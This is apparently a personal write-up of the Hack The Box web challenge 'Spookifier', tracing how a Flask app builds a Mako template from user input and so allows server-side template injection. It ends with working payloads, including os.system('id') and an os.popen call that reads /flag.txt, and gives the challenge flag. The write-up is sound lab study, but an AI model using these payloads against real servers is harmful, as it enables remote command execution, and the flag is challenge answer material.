---
type: challenge
platform: Hack The Box
category: Web
difficulty:
status: active
date_started: 2026-08-31
date_completed:
tags:
  - htb
  - challenge
---
## Overview

> [!note] Challenge Scenario
> There's a new trend of an application that generates a spooky name for you. Users of that application later discovered that their real names were also magically changed, causing havoc in their life. Could you help bring down this application?
> FIles [[web_spookifier.zip]]

## Enumeration

After extracting the challenge files, I started by reviewing the Flask application to understand how user-supplied input was processed.

![[challenges/Spookifier/_attachments/38dbe171d0c22787c817965f7c0f9a98_MD5.jpg]]

The application defines a `/` endpoint that accepts a `text` parameter:
Spookify(text) module were imported use raw text into that without validation.it's might be vuln

```python
@web.route('/')
def index():
    text = request.args.get('text')
    if(text):
        converted = spookify(text)
        return render_template('index.html', output=converted)

    return render_template('index.html', output='')
```

The `text` parameter is taken directly from the HTTP request and passed to the `spookify()` function without any input validation or sanitization:

```python
text = request.args.get('text')
converted = spookify(text)
```

I then followed the data flow into `spookify()`:

```python
def spookify(text):
    converted_fonts = change_font(text_list=text)
    return generate_render(converted_fonts=converted_fonts)
```

The `change_font()` function converts each character using one of the predefined font dictionaries. At first glance, this appears to simply transform the supplied text and does not execute it.

However, the important behavior appears in `generate_render()`:

```python
def generate_render(converted_fonts):
    result = '''
        <tr>
            <td>{0}</td>
        </tr>

        <tr>
            <td>{1}</td>
        </tr>

        <tr>
            <td>{2}</td>
        </tr>

        <tr>
            <td>{3}</td>
        </tr>
    '''.format(*converted_fonts)

    return Template(result).render()
```

The application imports Mako's `Template` class:

```python
from mako.template import Template
```

The converted user input is inserted into the `result` string using Python's `.format()`:

```python
result = '''...'''.format(*converted_fonts)
```

The resulting string is then passed directly to:

```python
Template(result).render()
```

This is the critical point in the application.

Instead of rendering a fixed, trusted Mako template and passing the user input as a normal variable, the application **constructs the Mako template source using user-controlled data and then compiles/renders that template**.

Therefore, the data flow is:

```text
HTTP GET parameter
       │
       ▼
request.args.get('text')
       │
       ▼
spookify(text)
       │
       ▼
change_font()
       │
       ▼
generate_render()
       │
       ▼
.format(*converted_fonts)
       │
       ▼
Template(result)
       │
       ▼
.render()
```

The vulnerability is consequently located at the boundary between:

```python
.format(*converted_fonts)
```

and:

```python
Template(result).render()
```

![[challenges/Spookifier/_attachments/47c4ef32ecc0d6d17711970cfed57923_MD5.jpg]]

## Vulnerability

The application uses **Mako's `Template()` constructor on a string containing user-controlled data**.

This creates a potential **Server-Side Template Injection (SSTI)** vulnerability because Mako template syntax contained in the generated template can potentially be interpreted as template code rather than displayed as ordinary text.

The font conversion does not provide effective protection against this issue. In particular, `font4` preserves a large set of special characters, meaning that characters relevant to template syntax can survive the transformation.

For example, `font4` contains mappings such as:

```python
'{': '{',
'}': '}',
'=': '=',
'(': '(',
')': ')',
```

and other special characters.

This makes it important to test whether Mako expressions inserted through the `text` parameter are interpreted when the generated template is rendered.

At this stage, the primary suspected vulnerability is therefore:

> **Mako Server-Side Template Injection (SSTI) caused by dynamically creating a Mako `Template` from user-controlled input.**
> `${7*7}`
> `${self.module.cache.util.os.system("id")}`

## Exploitation

```bash
# retrect the flag
<% import os; x = os.popen('cat /flag.txt').read() %> ${x}
```

## Flag

`HTB{t3mpl4t3_1nj3ct10n_C4n_3x1st5_4nywh343!!}`


